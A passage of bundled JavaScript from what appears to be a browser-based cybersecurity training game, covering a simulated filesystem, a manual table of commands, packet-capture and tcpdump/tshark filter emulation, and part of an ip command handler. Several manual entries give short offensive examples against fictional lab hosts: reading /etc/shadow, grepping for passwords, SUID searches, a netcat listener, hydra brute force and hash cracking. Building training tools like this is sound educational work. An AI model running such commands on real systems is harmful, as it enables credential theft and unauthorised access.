    put(p, content, o = {}) {
      this.mkdirp(dirname(p));
      const old = this.n.get(p);
      if (old && old.type === "d") throw new Error("Is a directory");
      const node = old ? Object.assign(old, { content, mtime: Date.now() }, o) : { type: "f", mode: 420, owner: "root", group: o.owner || "root", content, mtime: this.t, ...o };
      this.n.set(p, node);
      return node;
    }
    read(p) {
      return this.n.get(p)?.content ?? "";
    }
    append(p, s2) {
      const n = this.n.get(p);
      if (n) {
        n.content += s2;
        n.mtime = Date.now();
      } else this.put(p, s2);
    }
    list(p) {
      const pre = p === "/" ? "/" : p + "/";
      const out = [];
      for (const k of this.n.keys()) if (k !== "/" && k.startsWith(pre) && !k.slice(pre.length).includes("/")) out.push(k.slice(pre.length));
      return out.sort((a, b) => a.replace(/^\./, "").localeCompare(b.replace(/^\./, "")));
    }
    walk(p) {
      const pre = p === "/" ? "/" : p + "/";
      return [...this.n.keys()].filter((k) => k === p || k.startsWith(pre)).sort();
    }
    rm(p) {
      for (const k of this.walk(p)) if (k !== "/") this.n.delete(k);
    }
    can(u, p, m2) {
      if (u.uid === 0) return true;
      const bit = { r: 4, w: 2, x: 1 }[m2];
      const test = (n2, b) => {
        const cls = n2.owner === u.name ? 6 : u.groups.includes(n2.group) ? 3 : 0;
        return (n2.mode >> cls & b) === b;
      };
      let d = dirname(p);
      while (d !== "/") {
        const n2 = this.n.get(d);
        if (n2 && !test(n2, 1)) return false;
        d = dirname(d);
      }
      const n = this.n.get(p);
      return n ? test(n, bit) : false;
    }
    canCreate(u, p) {
      const n = this.n.get(p);
      return n ? this.can(u, p, "w") : !!this.n.get(dirname(p)) && this.can(u, dirname(p), "w") && this.can(u, dirname(p), "x");
    }
  };
  var modeStr = (n) => {
    const m2 = n.mode;
    let s2 = n.type;
    if (s2 === "f") s2 = "-";
    for (let i = 6; i >= 0; i -= 3) {
      const b = m2 >> i & 7;
      s2 += (b & 4 ? "r" : "-") + (b & 2 ? "w" : "-") + (b & 1 ? "x" : "-");
    }
    if (m2 & 2048) s2 = s2.slice(0, 3) + (m2 & 64 ? "s" : "S") + s2.slice(4);
    if (m2 & 512) s2 = s2.slice(0, 9) + (m2 & 1 ? "t" : "T");
    return s2;
  };

  // src/engine/man.js
  var m = (g, d, u, e, o) => ({ g, d, u, e, o });
  var MAN = {
    ls: m("Files", "list files in a folder", "ls [-l] [-a] [folder]", ["ls -la ~", "ls /etc"], ["-l  long format with owner and permissions", "-a  include hidden files (names starting with a dot)", "-t  newest first"]),
    cd: m("Files", "change folder", "cd [folder]", ["cd /var/log", "cd ..", "cd ~"]),
    pwd: m("Files", "print the current folder", "pwd", ["pwd"]),
    cat: m("Files", "print a file", "cat file...", ["cat /etc/passwd", "cat -n script.sh"]),
    cp: m("Files", "copy files", "cp [-r] source target", ["cp config.txt config.bak"]),
    mv: m("Files", "move or rename", "mv source target", ["mv a.txt b.txt"]),
    rm: m("Files", "delete files", "rm [-r] file...", ["rm /tmp/old.txt"]),
    mkdir: m("Files", "make a folder", "mkdir name", ["mkdir loot"]),
    touch: m("Files", "create an empty file", "touch file", ["touch notes.txt"]),
    nano: m("Files", "open a file in the editor window", "nano file", ["sudo nano /etc/ssh/sshd_config"]),
    stat: m("Files", "show details of a file", "stat file", ["stat /etc/shadow"]),
    file: m("Files", "guess what kind of file this is", "file name", ["file invoice.pdf"]),
    diff: m("Files", "compare two files", "diff a b", ["diff good.conf bad.conf"]),
    find: m("Files", "search for files by name, type or permission", "find [folder] [tests]", ['find / -name "*.bak" 2>/dev/null', "find / -perm -4000 2>/dev/null", "find /tmp -mmin -30"], ["-name PATTERN   match the file name", "-perm -4000     SUID programs, which run as their owner", "-writable       files you can change", "-mmin -30       changed in the last 30 minutes", "-exec CMD {} \\; run a command on each result"]),
    chmod: m("Files", "change permissions", "chmod MODE file", ["chmod 600 id_ed25519", "chmod +x scan.sh", "chmod o-w backup.sh"], ["r=4 w=2 x=1, in the order owner, group, others", "600 = only the owner can read and write"]),
    chown: m("Files", "change the owner", "chown user file", ["sudo chown root /opt/backup.sh"]),
    grep: m("Text", "keep only the lines that match", "grep [-i] [-v] [-c] [-r] PATTERN [file]", ['grep "Failed password" /var/log/auth.log', "grep -r password /var/www 2>/dev/null"], ["-i  ignore case", "-v  lines that do NOT match", "-c  count the matches", "-r  search a whole folder", '-E  extended patterns, so | means "or"']),
    awk: m("Text", "pick columns out of text", "awk '{print $1}' [file]", ["awk '{print $1}' access.log", "awk -F: '{print $1,$7}' /etc/passwd"], ["$1, $2 ...  the first, second ... column", "$NF         the last column", '-F:         split on ":" instead of spaces']),
    sed: m("Text", "edit text by pattern", "sed [-i] 's/old/new/' [file]", ["sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config"], ["-i  change the file itself"]),
    sort: m("Text", "sort lines", "sort [-n] [-r]", ["sort -rn counts.txt"]),
    uniq: m("Text", "collapse repeated lines", "uniq [-c]", ["sort ips.txt | uniq -c"], ["-c  count each one. Sort first: uniq only sees neighbours"]),
    cut: m("Text", "cut out columns", "cut -d: -f1 file", ["cut -d: -f1 /etc/passwd"]),
    tr: m("Text", "swap characters", "tr 'a-z' 'A-Z'", ["echo hello | tr 'a-z' 'A-Z'"]),
    wc: m("Text", "count lines, words, characters", "wc [-l]", ["wc -l auth.log"]),
    head: m("Text", "first lines", "head [-n 10] file", ["head -5 access.log"]),
    tail: m("Text", "last lines, or follow a growing file", "tail [-n 10] [-f] file", ["tail -f /var/log/auth.log"]),
    strings: m("Text", "readable text inside a binary", "strings file", ["strings suspicious.bin"]),
    xxd: m("Text", "hex view of a file", "xxd file", ["xxd -l 64 file.bin"]),
    tee: m("Text", "write to a file and the screen", "command | tee file", ['echo "rule" | sudo tee -a file.conf']),
    echo: m("Text", "print text", "echo text", ['echo "hello" > note.txt']),
    whoami: m("Identity", "print your user name", "whoami", ["whoami"]),
    id: m("Identity", "print your user and groups", "id [user]", ["id", "id deploy"]),
    sudo: m("Identity", "run a command as root", "sudo command", ["sudo -l", "sudo cat /etc/shadow"], ["-l  list what you are allowed to run", "-i  open a root shell"]),
    su: m("Identity", "switch user", "su [-] user", ["su - alice"]),
    passwd: m("Identity", "change a password", "passwd [user]", ["sudo passwd deploy"]),
    usermod: m("Identity", "change a user", "usermod [-L|-U] user", ["sudo usermod -L mira"], ["-L  lock the password", "-s /usr/sbin/nologin  remove shell access"]),
    userdel: m("Identity", "delete a user", "userdel [-r] user", ["sudo userdel -r support"]),
    who: m("Identity", "who is logged in", "who", ["who"]),
    last: m("Identity", "recent logins", "last", ["last"]),
    ps: m("System", "list processes", "ps aux", ["ps aux", "ps aux | grep bash"]),
    kill: m("System", "stop a process by number", "kill PID", ["sudo kill 4312"]),
    pkill: m("System", "stop processes by name or user", "pkill name | pkill -u user", ["sudo pkill -u mallory"]),
    ss: m("System", "show sockets and connections", "ss -tulpn | ss -tnp", ["ss -tulpn", "ss -tnp"], ["-l  listening sockets", "-p  which process owns it"]),
    systemctl: m("System", "control services", "systemctl status|restart|stop NAME", ["systemctl", "sudo systemctl restart ssh"]),
    journalctl: m("System", "read the system journal", "journalctl [-u service]", ["sudo journalctl -u ssh -n 20"]),
    crontab: m("System", "scheduled jobs of a user", "crontab -l | -r", ["sudo crontab -u www-data -l"]),
    ip: m("Network", "show and change addresses, links, routes and neighbours", "ip addr | link | route | neigh", ["ip addr", "ip route", "ip neigh", "ip route get 10.3.0.10", "sudo ip link set eth0 up", "sudo ip addr add 10.20.5.20/26 dev eth0", "sudo ip route add 10.3.0.0/24 via 10.12.0.2"], ["ip a      your addresses", "ip r      your routes: which gateway leads where", "ip neigh  which hardware (MAC) address belongs to which IP nearby"]),
    traceroute: m("Network", "list every router on the way to a host", "traceroute host", ["traceroute 10.3.0.10"], ["* * *  that hop did not answer", "!N     that router has no route any further"]),
    ipcalc: m("Network", "work out a subnet", "ipcalc ADDRESS/PREFIX", ["ipcalc 192.168.40.0/26"]),
    arp: m("Network", "IP to hardware address table", "arp -a", ["arp -a"]),
    getent: m("Network", "look a name up the way programs do (hosts file first, then DNS)", "getent hosts NAME", ["getent hosts intranet.tayri.lab"]),
    tshark: m("Network", "analyse a capture file", "tshark -r FILE [-Y filter] [-T fields -e FIELD]", ["tshark -r office.pcap -q -z conv,ip", "tshark -r office.pcap -Y 'http.request'", "tshark -r office.pcap -Y 'dns' -T fields -e ip.src -e dns.qry.name", "tshark -r office.pcap -q -z follow,tcp,ascii,0"], ["-Y  show only packets that match, e.g. ip.addr == 10.0.0.5 && tcp.port == 80", "-T fields -e NAME  print only these columns", "-z conv,ip  who talked to whom", "-z follow,tcp,ascii,N  read conversation number N"]),
    ping: m("Network", "is this host answering?", "ping [-c 3] host", ["ping -c 3 web01"]),
    dig: m("Network", "ask DNS", "dig [@server] name [TYPE]", ["dig shop.tayri.lab", "dig tayri.lab MX", "dig -x 10.10.10.20", "dig @ns1.tayri.lab tayri.lab AXFR"], ["A      name to address", "CNAME  an alias for another name", "MX     mail servers, lowest number first", "-x     address back to name", "+short only the answer"]),
    whois: m("Network", "who registered a name", "whois domain", ["whois tayri.lab"]),
    curl: m("Network", "fetch a web page or call an API", "curl [-i] [-d data] URL", ["curl -i http://shop.tayri.lab/", "curl -d 'user=a&pass=b' http://shop.tayri.lab/login"], ["-i  show the response headers", "-d  send form data", "-b  send a cookie", "-H  add a header", "-L  follow redirects"]),
    ssh: m("Network", "log in to another machine", "ssh [-i key] user@host", ["ssh deploy@web01", "ssh -i id_ed25519 mira@files01"]),
    scp: m("Network", "copy files over ssh", "scp user@host:/path .", ["scp deploy@web01:/etc/hosts ."]),
    nc: m("Network", "raw network connections", "nc -lvnp PORT | nc -zv HOST PORT", ["nc -lvnp 4444", "nc -zv web01 22"], ["-l  listen for a connection", "-z  only test the port"]),
    tcpdump: m("Network", "watch packets, live or from a file", "tcpdump [-n] [-A] [-c N] [-r FILE] [-w FILE] [filter]", ["sudo tcpdump -n -c 10 host 10.10.10.20", "sudo tcpdump -A port 80", "tcpdump -n -r capture.pcap", "tcpdump -n -r capture.pcap 'src host 10.0.0.5 and dst port 53'"], ["-n    show numbers, not names", "-A    print the text inside each packet", "-c N  stop after N packets", "-r F  read a saved capture (no sudo needed)", "-w F  save packets to a file", "-ttt  show the time since the previous packet", "Flags: [S] open, [S.] open accepted, [.] ack, [P.] data, [F.] close, [R.] refused"]),
    python3: m("Network", "a quick web server", "python3 -m http.server PORT", ["python3 -m http.server 8000"]),
    nmap: m("Attack", "find hosts, open ports and versions", "nmap [options] target", ["nmap -sV web01", "nmap -sn 10.10.10.0/24", "nmap -p- 10.10.10.20"], ["-sn   only find live hosts", "-sV   ask each port what software it runs", "-p-   all 65535 ports (-p 22,80 for a few)", "-sS   half-open SYN scan (needs sudo)", "-T2   slower and quieter, -T4 faster and louder"]),
    gobuster: m("Attack", "guess hidden web paths", "gobuster dir -u URL -w WORDLIST", ["gobuster dir -u http://shop.tayri.lab -w /usr/share/wordlists/dirs.txt"]),
    hydra: m("Attack", "try many passwords against a login", "hydra -l USER -P WORDLIST ssh://HOST", ["hydra -l deploy -P /usr/share/wordlists/common.txt ssh://web01"]),
    john: m("Attack", "crack password hashes offline", "john --wordlist=FILE [--format=raw-md5] HASHES", ["john --wordlist=/usr/share/wordlists/common.txt hashes.txt", "john --show hashes.txt"]),
    hashcat: m("Attack", "crack hashes by mode number", "hashcat -m 0 -a 0 HASHES WORDLIST", ["hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/common.txt"]),
    hashid: m("Attack", "identify a hash type", "hashid HASH", ["hashid 5f4dcc3b5aa765d61d8327deb882cf99"]),
    submit: m("Attack", "hand in a flag you found", "submit FLAG{...}", ["submit FLAG{example}"]),
    answer: m("Help", "answer a question in a mission step", "answer YOUR ANSWER", ["answer 10.10.10.20"]),
    labcheck: m("Help", "check your work in a fix-it mission", "labcheck", ["labcheck"]),
    newip: m("Attack", "move to another lab address after a block", "newip", ["newip"]),
    ufw: m("Defense", "simple firewall", "ufw allow|deny|insert|status|enable", ["sudo ufw status", "sudo ufw default deny incoming", "sudo ufw allow 443", "sudo ufw insert 1 deny from 203.0.113.66"], ["Rules are read top to bottom and the first match wins", "ufw allow from NETWORK to any port N   allow only one source", "ufw delete N                           remove rule number N", "ufw route allow from A to B port N     on a router: traffic passing through", "ufw default deny routed                on a router: block the rest"]),
    "fail2ban-client": m("Defense", "see and manage automatic bans", "fail2ban-client status sshd", ["sudo fail2ban-client status sshd"]),
    isolate: m("Defense", "cut a host off from the network", "isolate HOST [off]", ["sudo isolate ws07", "sudo isolate ws07 off"]),
    base64: m("Crypto", "encode or decode base64", "base64 [-d] [file]", ["echo aGk= | base64 -d"]),
    md5sum: m("Crypto", "MD5 fingerprint (broken, for old files only)", "md5sum file", ["md5sum a.txt"]),
    sha256sum: m("Crypto", "SHA-256 fingerprint", "sha256sum file | sha256sum -c list", ["sha256sum update.bin", "sha256sum -c SHA256SUMS"]),
    openssl: m("Crypto", "encryption toolkit", "openssl enc -aes-256-cbc -pbkdf2 -a -in F -out F", ["openssl enc -aes-256-cbc -pbkdf2 -a -in secret.txt -out secret.enc", "openssl enc -d -aes-256-cbc -pbkdf2 -a -in secret.enc", "openssl rand -hex 16"]),
    man: m("Help", "read the manual", "man command", ["man nmap"]),
    help: m("Help", "list the commands here", "help", ["help"]),
    history: m("Help", "commands you typed", "history", ["history"]),
    clear: m("Help", "clear the screen", "clear", ["clear"]),
    exit: m("Help", "leave this shell or machine", "exit", ["exit"]),
    neofetch: m("Help", "system summary", "neofetch", ["neofetch"])
  };

  // src/engine/net.js
  var ipNum = (ip) => ip.split(".").reduce((a, b) => a * 256 + +b, 0);
  var numIp = (n) => [24, 16, 8, 0].map((s2) => Math.floor(n / 2 ** s2) % 256).join(".");
  var validIp = (s2) => isIp(s2 || "") && s2.split(".").every((o) => +o <= 255);
  var maskOf = (plen) => numIp(2 ** 32 - 2 ** (32 - plen));
  var macOf = (seed) => "52:54:00:" + md52(seed).slice(0, 6).match(/../g).join(":");
  function cidr(s2) {
    const [ip, p = "32"] = String(s2).split("/");
    if (!validIp(ip) || !/^\d+$/.test(p) || +p > 32) return null;
    const plen = +p, size = 2 ** (32 - plen), net = Math.floor(ipNum(ip) / size) * size;
    return { ip, plen, size, net: numIp(net), bcast: numIp(net + size - 1), first: plen >= 31 ? numIp(net) : numIp(net + 1), last: plen >= 31 ? numIp(net + size - 1) : numIp(net + size - 2), hosts: plen >= 31 ? size : size - 2 };
  }
  var UDP = /* @__PURE__ */ new Set(["DNS", "NTP", "UDP"]);
  var l4 = (p) => p.proto === "ARP" ? "arp" : p.proto === "ICMP" ? "icmp" : UDP.has(p.proto) ? "udp" : "tcp";
  var plenOf = (p) => p.len ?? (p.data || "").length;
  function stamp(t2) {
    return `${hms(t2)}.${String(Math.floor(t2 % 1e3 * 1e3)).padStart(6, "0")}`;
  }
  function fmtPkt(p) {
    if (p.proto === "ARP") return `ARP, ${p.info}, length 28`;
    const end = (ip, port) => port == null ? ip : `${ip}.${port}`;
    const head = `IP ${end(p.src, p.sport)} > ${end(p.dst, p.dport)}: `;
    if (p.proto === "ICMP") return `${head}ICMP ${p.info || "echo request"}, length 64`;
    if (l4(p) === "udp") return head + (p.info || `UDP, length ${plenOf(p)}`);
    const f2 = p.flags || (plenOf(p) ? "P." : "S"), n = plenOf(p);
    const app = ["HTTP", "FTP", "SMTP"].includes(p.proto) && p.info ? `: ${p.proto}: ${p.info}` : "";
    return `${head}Flags [${f2}], ${f2.includes("S") || !n ? `seq ${p.seq ?? 0}, ` : `seq ${p.seq ?? 1}:${(p.seq ?? 1) + n}, `}${f2.includes(".") ? `ack ${p.ack ?? 1}, ` : ""}win ${f2.includes("R") ? 0 : 64240}, length ${n}${app}`;
  }
  var BIT = { "tcp-fin": "F", "tcp-syn": "S", "tcp-rst": "R", "tcp-push": "P", "tcp-ack": "." };
  var flagSet = (p) => new Set(p.flags || (plenOf(p) ? "P." : "S"));
  function bpf(text, resolve = (x) => x) {
    const bad = () => {
      throw new Error("tcpdump: can't parse filter expression: syntax error");
    };
    const tests = [];
    const src = text.trim().replace(/tcp\[(?:tcpflags|13)\]\s*(?:&\s*\(?([\w\-|\s]+?)\)?\s*)?(==|!=|=)\s*\(?([\w-]+(?:\s*\|\s*[\w-]+)*)\)?/g, (_, mask, op, want) => {
      const bits = (s2) => s2.split("|").map((b) => b.trim()).filter((b) => b !== "0").map((b) => BIT[b] || bad());
      const M = mask ? bits(mask) : Object.values(BIT), W2 = new Set(bits(want));
      tests.push((p) => {
        if (l4(p) !== "tcp") return false;
        const f2 = flagSet(p);
        const eq = M.every((b) => f2.has(b) === W2.has(b));
        return op === "!=" ? !eq : eq;
      });
      return ` @${tests.length - 1} `;
    });
    if (!src) return () => true;
    const T = src.match(/\(|\)|&&|\|\||!|[^\s()!]+/g);
    let i = 0;
    const prim = () => {
      const t2 = T[i++];
      if (t2 == null) bad();
      if (t2 === "(") {
        const e2 = expr();
        if (T[i++] !== ")") bad();
        return e2;
      }
      if (t2 === "not" || t2 === "!") {
        const e2 = prim();
        return (p) => !e2(p);
      }
      if (t2[0] === "@") return tests[+t2.slice(1)];
      let proto = null, dir = null, k = t2;
      if (["tcp", "udp", "icmp", "arp", "ip"].includes(k)) {
        proto = k;
        if (!["src", "dst", "host", "net", "port", "portrange"].includes(T[i])) return (p) => proto === "ip" ? p.proto !== "ARP" : l4(p) === proto;
        k = T[i++];
      }
      if (k === "src" || k === "dst") {
        dir = k;
        k = ["host", "net", "port", "portrange"].includes(T[i]) ? T[i++] : "host";
      }
      if (!["host", "net", "port", "portrange"].includes(k)) bad();
      const v = T[i++];
      if (v == null) bad();
      let hit;
      if (k === "host") {
        const ip = resolve(v);
        if (!ip) throw new Error(`tcpdump: unknown host '${v}'`);
        hit = (p, s2) => p[s2] === ip;
      } else if (k === "net") {
        if (!cidr(v)) bad();
        hit = (p, s2) => inCidr(p[s2], v);
      } else if (k === "port") {
        const n = { http: 80, https: 443, domain: 53, ssh: 22 }[v] || +v;
        if (!n) bad();
        hit = (p, s2) => (s2 === "src" ? p.sport : p.dport) === n;
      } else {
        const [a, b] = v.split("-").map(Number);
        if (!a || !b) bad();
        hit = (p, s2) => {
          const n = s2 === "src" ? p.sport : p.dport;
          return n >= a && n <= b;
        };
      }
      return (p) => (!proto || proto === "ip" || l4(p) === proto) && (dir ? hit(p, dir) : hit(p, "src") || hit(p, "dst"));
    };
    const expr = () => {
      let a = prim();
      while (i < T.length && T[i] !== ")") {
        const op = T[i];
        if (["and", "&&"].includes(op)) {
          i++;
          const x = a, b = prim();
          a = (p) => x(p) && b(p);
        } else if (["or", "||"].includes(op)) {
          i++;
          const x = a, b = prim();
          a = (p) => x(p) || b(p);
        } else bad();
      }
      return a;
    };
    const e = expr();
    if (i < T.length) bad();
    return e;
  }
  function packPcap(w, pkts) {
    const P = pkts.map((p, i) => ({ ...p, no: i + 1 }));
    const text = `\xD4\xC3\xB2\xA1${md52(JSON.stringify(P)).slice(0, 12)}\0` + P.map((p) => `\0${p.src}\0${p.dst}\0${p.data || p.qname || ""}\0`).join("");
    (w.data.pcaps ??= /* @__PURE__ */ new Map()).set(text, P);
    return text;
  }
  var readPcap = (w, text) => w.data.pcaps?.get(text) || null;
  var Capture = class {
    constructor(t0) {
      this.t0 = t0;
      this.P = [];
      this.id = 4e3;
    }
    add(at, p) {
      this.P.push({ ...p, t: this.t0 + at });
      return this;
    }
    /* one TCP conversation: handshake, data, close. msgs: [fromClient, info, data, len] */
    tcp(at, c3, s2, sport2, dport, proto = "TCP", msgs = [], gap = 18) {
      let t2 = at, a = 1, b = 1;
      const C = { src: c3, dst: s2, sport: sport2, dport }, S = { src: s2, dst: c3, sport: dport, dport: sport2 };
      const seq = 1e5 + sport2 * 7919 % 8e5;
      this.add(t2, { ...C, proto: "TCP", flags: "S", seq });
      this.add(t2 += gap, { ...S, proto: "TCP", flags: "S.", seq: seq + 5077, ack: seq + 1 });
      this.add(t2 += gap, { ...C, proto: "TCP", flags: ".", seq: 1 });
      for (const [mine3, info, data, len] of msgs) {
        const n = len ?? data.length;
        this.add(t2 += gap, { ...mine3 ? C : S, proto, flags: "P.", info, data, len: n, seq: mine3 ? a : b, ack: mine3 ? b : a });
        if (mine3) a += n;
        else b += n;
        this.add(t2 += gap / 2, { ...mine3 ? S : C, proto: "TCP", flags: ".", seq: mine3 ? b : a, ack: mine3 ? a : b });
      }
      this.add(t2 += gap, { ...C, proto: "TCP", flags: "F.", seq: a, ack: b });
      this.add(t2 += gap, { ...S, proto: "TCP", flags: "F.", seq: b, ack: a + 1 });
      return this;
    }
    tls(at, c3, s2, sport2, name, sizes = [612, 1380]) {
      const noise = (n) => Array.from({ length: n }, (_, i) => String.fromCharCode(161 + (i * 37 + sport2) % 90)).join("");
      return this.tcp(at, c3, s2, sport2, 443, "TLSv1.3", [[true, "Client Hello", `${noise(20)}\0${name}\0${noise(30)}`, 517], [false, "Server Hello", noise(70), 1420], ...sizes.map((n, i) => [i % 2 === 0, "Application Data", noise(60), n])]).name(name);
    }
    name(n) {
      for (let i = this.P.length - 1; i >= 0; i--) if (this.P[i].info === "Client Hello") {
        this.P[i].sni = n;
        break;
      }
      return this;
    }
    dns(at, c3, ns, name, ans, type = "A") {
      const id = ++this.id, sport2 = 4e4 + id % 2e4;
      this.add(at, { src: c3, dst: ns, sport: sport2, dport: 53, proto: "DNS", qname: name, qtype: type, info: `${id}+ ${type}? ${name}. (${name.length + 18})`, len: name.length + 18 });
      return this.add(at + 9, { src: ns, dst: c3, sport: 53, dport: sport2, proto: "DNS", qname: name, qtype: type, reply: true, info: `${id} ${ans ? `1/0/0 ${type} ${ans}` : "NXDomain 0/1/0"} (${name.length + 34})`, len: name.length + 34 });
    }
    done() {
      return this.P.sort((a, b) => a.t - b.t);
    }
  };
  var TSHARK_FIELDS = {
    "frame.number": (p) => p.no,
    "frame.len": (p) => plenOf(p) + 54,
    "frame.time_relative": (p, all) => ((p.t - all[0].t) / 1e3).toFixed(6),
    "frame.time": (p) => stamp(p.t),
    "ip.src": (p) => p.src,
    "ip.dst": (p) => p.dst,
    "tcp.srcport": (p) => l4(p) === "tcp" ? p.sport : "",
    "tcp.dstport": (p) => l4(p) === "tcp" ? p.dport : "",
    "udp.srcport": (p) => l4(p) === "udp" ? p.sport : "",
    "udp.dstport": (p) => l4(p) === "udp" ? p.dport : "",
    "tcp.len": (p) => l4(p) === "tcp" ? plenOf(p) : "",
    "tcp.stream": (p, all) => l4(p) === "tcp" ? streamsOf(all).get(streamKey(p)) : "",
    "dns.qry.name": (p) => p.qname || "",
    "dns.flags.response": (p) => p.proto === "DNS" ? p.reply ? 1 : 0 : "",
    "http.request.method": (p) => p.proto === "HTTP" && p.data?.match(/^([A-Z]+) \S+ HTTP/)?.[1] || "",
    "http.request.uri": (p) => p.proto === "HTTP" && p.data?.match(/^[A-Z]+ (\S+) HTTP/)?.[1] || "",
    "http.host": (p) => p.proto === "HTTP" && p.data?.match(/^Host: (.+?)\r?$/mi)?.[1] || "",
    "http.user_agent": (p) => p.proto === "HTTP" && p.data?.match(/^User-Agent: (.+?)\r?$/mi)?.[1] || "",
    "http.response.code": (p) => p.proto === "HTTP" && p.data?.match(/^HTTP\/1\.1 (\d+)/)?.[1] || "",
    "tls.handshake.extensions_server_name": (p) => p.sni || "",
    "tcp.flags.syn": (p) => l4(p) === "tcp" ? +flagSet(p).has("S") : "",
    "tcp.flags.ack": (p) => l4(p) === "tcp" ? +flagSet(p).has(".") : "",
    "tcp.flags.reset": (p) => l4(p) === "tcp" ? +flagSet(p).has("R") : ""
  };
  var MULTI = { "ip.addr": ["ip.src", "ip.dst"], "tcp.port": ["tcp.srcport", "tcp.dstport"], "udp.port": ["udp.srcport", "udp.dstport"] };
  var streamKey = (p) => [`${p.src}:${p.sport}`, `${p.dst}:${p.dport}`].sort().join("|");
  function streamsOf(all) {
    if (all._st) return all._st;
    const m2 = /* @__PURE__ */ new Map();
    for (const p of all) if (l4(p) === "tcp" && !m2.has(streamKey(p))) m2.set(streamKey(p), m2.size);
    Object.defineProperty(all, "_st", { value: m2 });
    return m2;
  }
  function displayFilter(text) {
    const T = text.match(/"[^"]*"|\(|\)|&&|\|\||==|!=|>=|<=|>|<|!|[^\s()!=<>&|"]+/g) || [];
    let i = 0;
    const bad = (m2) => {
      throw new Error(`tshark: ${m2 || `"${text}" is not a valid display filter`}`);
    };
    const get2 = (f2) => MULTI[f2] || (TSHARK_FIELDS[f2] ? [f2] : bad(`"${f2}" is not a field this tshark knows`));
    const prim = () => {
      const t2 = T[i++];
      if (t2 == null) bad();
      if (t2 === "(") {
        const e2 = expr();
        if (T[i++] !== ")") bad();
        return e2;
      }
      if (t2 === "!" || t2 === "not") {
        const e2 = prim();
        return (p, a) => !e2(p, a);
      }
      const op = T[i];
      if (["==", "!=", ">", "<", ">=", "<=", "eq", "contains"].includes(op)) {
        i++;
        const F2 = get2(t2), v = (T[i++] ?? bad()).replace(/^"|"$/g, "");
        const cmp = { "==": (a) => String(a) === v, eq: (a) => String(a) === v, contains: (a) => String(a).includes(v), ">": (a) => a !== "" && +a > +v, "<": (a) => a !== "" && +a < +v, ">=": (a) => a !== "" && +a >= +v, "<=": (a) => a !== "" && +a <= +v };
        return op === "!=" ? (p, a) => F2.every((f2) => String(TSHARK_FIELDS[f2](p, a)) !== v) : (p, a) => F2.some((f2) => cmp[op](TSHARK_FIELDS[f2](p, a)));
      }
      if (t2 === "http.request") return (p) => TSHARK_FIELDS["http.request.method"](p) !== "";
      if (t2 === "http.response") return (p) => TSHARK_FIELDS["http.response.code"](p) !== "";
      if (["tcp", "udp", "icmp", "arp"].includes(t2)) return (p) => l4(p) === t2;
      if (t2 === "ip") return (p) => p.proto !== "ARP";
      if (["http", "dns"].includes(t2)) return (p) => p.proto === t2.toUpperCase();
      if (t2 === "tls") return (p) => p.proto.startsWith("TLS");
      const F = get2(t2);
      return (p, a) => F.some((f2) => TSHARK_FIELDS[f2](p, a) !== "");
    };
    const and = () => {
      let a = prim();
      while (["&&", "and"].includes(T[i])) {
        i++;
        const x = a, b = prim();
        a = (p, z) => x(p, z) && b(p, z);
      }
      return a;
    };
    const expr = () => {
      let a = and();
      while (["||", "or"].includes(T[i])) {
        i++;
        const x = a, b = and();
        a = (p, z) => x(p, z) || b(p, z);
      }
      return a;
    };
    const e = expr();
    if (i < T.length) bad();
    return e;
  }
  var tsharkLine = (p, all) => `${lpad(p.no, 5)} ${lpad(((p.t - all[0].t) / 1e3).toFixed(6), 11)} ${lpad(p.src || "", 15)} \u2192 ${pad(p.dst || "", 15)} ${pad(p.proto, 7)} ${lpad(plenOf(p) + 54, 5)} ${l4(p) === "tcp" ? p.proto === "TCP" ? `${p.sport} \u2192 ${p.dport} [${[...flagSet(p)].map((f2) => ({ S: "SYN", ".": "ACK", F: "FIN", R: "RST", P: "PSH" })[f2]).join(", ")}] Len=${plenOf(p)}` : p.info : p.proto === "DNS" ? `Standard query ${p.reply ? "response " : ""}${p.info.replace(/ \(\d+\)$/, "")}` : p.info}`;

  // src/engine/netcmds.js
  function installNet({ def: def2, opt: opt2, E: E2 }) {
    const RT = "RTNETLINK answers: ";
    const needRoot = (x) => {
      if (x.u.uid !== 0) throw E2(RT + "Operation not permitted", 2);
    };
    const tryf = (fn) => {
      try {
        return fn();
      } catch (e) {
        throw E2(e.message);
      }
    };
    const nicOf = (x, name) => x.h.nics.find((n) => n.dev === name) || (() => {
      throw E2(`Cannot find device "${name}"`);
    })();
    const argAfter = (a, k) => {
      const i = a.indexOf(k);
      return i >= 0 ? a[i + 1] : null;
    };
    def2("ip ifconfig", (x) => {
      const a = x.args.filter((q) => !/^-(4|c|color)/.test(q)), br = a.includes("-br") || a.includes("-brief");
      const A = a.filter((q) => q[0] !== "-");
      const [obj2 = "addr", act = "show", ...r] = A, h2 = x.h;
      const is = (full) => full.startsWith(obj2);
      const changed = () => {
        h2.syncNics();
        x.w.emit("hosts");
      };
      if (is("link")) {
        if (act === "set") {
          needRoot(x);
          const d = r[0] === "dev" ? r[1] : r[0], n = nicOf(x, d);
          if (r.includes("up")) n.up = true;
          else if (r.includes("down")) {
            n.up = false;
            h2.rt = h2.rt.filter((q) => q.dev !== n.dev);
          } else throw E2("usage: ip link set DEV up|down");
          changed();
          x.w.emit("net", { host: h2.name });
          return;
        }
        x.out("1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 state UNKNOWN\n    link/loopback 00:00:00:00:00:00\n");
        h2.nics.forEach((n, k) => x.out(`${k + 2}: ${n.dev}: <BROADCAST,MULTICAST${n.up ? ",UP,LOWER_UP" : ""}> mtu 1500 state ${n.up ? c.green("UP") : c.red("DOWN")}
    link/ether ${c.yellow(n.mac)} brd ff:ff:ff:ff:ff:ff
`));
        return;
      }
      if (is("addr") || is("address")) {
        if (act === "add" || act === "del") {
          needRoot(x);
          const k = cidr(r[0] || ""), dev = argAfter(r, "dev");
          if (!k || !dev) throw E2(`usage: ip addr ${act} ADDRESS/PREFIX dev DEV`);
          const n = nicOf(x, dev);
          if (act === "add") {
            if (n.addrs.some((q) => q.ip === k.ip && q.plen === k.plen)) throw E2(RT + "File exists", 2);
            n.addrs.push({ ip: k.ip, plen: r[0].includes("/") ? k.plen : 32 });
          } else {
            const i = n.addrs.findIndex((q) => q.ip === k.ip && (!r[0].includes("/") || q.plen === k.plen));
            if (i < 0) throw E2(RT + "Cannot assign requested address", 2);
            n.addrs.splice(i, 1);
            h2.rt = h2.rt.filter((q) => !q.via || h2.nics.some((m2) => m2.up && m2.addrs.some((z) => cidr(`${q.via}/${z.plen}`).net === cidr(`${z.ip}/${z.plen}`).net)));
          }
